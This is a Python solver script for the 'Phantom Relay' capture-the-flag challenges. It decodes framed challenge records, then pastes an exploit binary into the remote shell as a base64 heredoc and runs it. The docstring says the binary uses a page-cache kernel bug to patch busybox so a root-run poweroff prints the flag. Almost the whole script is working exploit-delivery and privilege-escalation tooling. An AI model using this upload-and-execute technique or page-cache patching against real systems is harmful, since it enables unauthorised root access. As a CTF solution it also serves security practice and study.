#!/usr/bin/env python3
"""Phantom Relay (386) / Phantom Relay Blackout (387) solver.

usage: solve.py HOST PORT [EXPLOIT_BINARY]
 1. decode the live FRAME record(s) (inverse of frame-codec, see codec.py)
 2. wait for the guest shell, upload the d3kbus page-cache exploit (gzip+base64 heredoc)
 3. exploit patches busybox halt_main in page cache, kills the ctf shell; root rcS runs
    `poweroff` -> patched applet prints /flag.
"""
import base64, gzip, hashlib, os, re, socket, sys, time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(os.path.dirname(HERE), '386_Phantom_Relay'))
from codec import decode

host, port = sys.argv[1], int(sys.argv[2])
exp_path = sys.argv[3] if len(sys.argv) > 3 else os.path.join(os.path.dirname(HERE), '386_Phantom_Relay', 'exp_tiny')

s = socket.create_connection((host, port))
s.settimeout(1)
log = open(os.path.join(HERE, 'session.log'), 'ab')
buf = b''


def rd():
    global buf
    try:
        d = s.recv(65536)
    except socket.timeout:
        return b''
    if not d:
        raise EOFError(buf[-2000:])
    log.write(d); log.flush()
    sys.stdout.write(d.decode(errors='replace')); sys.stdout.flush()
    buf += d
    return d


def until(pat, timeout=300):
    global buf
    t = time.time()
    while time.time() - t < timeout:
        m = re.search(pat, buf)
        if m:
            buf = buf[m.end():]
            return m
        rd()
    raise TimeoutError(pat)


def send(x):
    log.write(b'\n>>> ' + x); log.flush()
    s.sendall(x)


# framing stage(s): answer every FRAME record until the relay accepts (NOFRAME=1: local qemu test)
frames = []
while not os.environ.get('NOFRAME'):
    m = until(rb'FRAME ([0-9a-fA-F]{16}) ([0-9a-fA-F]+)')
    frames.append(decode(bytes.fromhex(m[1].decode()), bytes.fromhex(m[2].decode())))
    p = until(rb'Submit ([^\n]*)hexadecimal[^\n]*\n?', 30)
    # 387 Blackout stage 2 asks for SHA256 of all recovered frames (raw bytes, transmission order)
    ans = hashlib.sha256(b''.join(frames)).hexdigest() if b'SHA256' in p[1] else frames[-1].hex()
    send(ans.encode() + b'\n')
    # either another FRAME arrives or the guest boots
    t = time.time()
    while not re.search(rb'FRAME [0-9a-fA-F]{16} |\$ |[Aa]ccepted|[Ss]tarting', buf) and time.time() - t < 60:
        rd()
    if not re.search(rb'FRAME [0-9a-fA-F]{16} ', buf):
        break

until(rb'\$ ', 1800)
time.sleep(1)
send(b'\nid\n')
until(rb'uid=\d+', 60)
until(rb'\$ ', 30)

raw = open(exp_path, 'rb').read()
b64 = base64.b64encode(gzip.compress(raw, 9)).decode()
lines = [b64[i:i + 76] for i in range(0, len(b64), 76)]
send(b"cat > /tmp/e.b64 <<'EOF'\n")
for ln in lines:
    until(rb'> ', 30)
    send(ln.encode() + b'\n')
until(rb'> ', 30)
send(b'EOF\n')
until(rb'\$ ', 30)
send(b'base64 -d /tmp/e.b64 | gunzip > /tmp/e; chmod +x /tmp/e; md5sum /tmp/e\n')
until(rb'([0-9a-f]{32})  /tmp/e', 30)
print('\n[local md5]', hashlib.md5(raw).hexdigest())
until(rb'\$ ', 30)
send(b'/tmp/e\n')
m = until(rb'(TAS\{[^}\r\n]*\})', 300)
flag = m[1].decode()
print('\n[FLAG]', flag)
t = time.time()
while time.time() - t < 3:
    try:
        rd()
    except EOFError:
        break
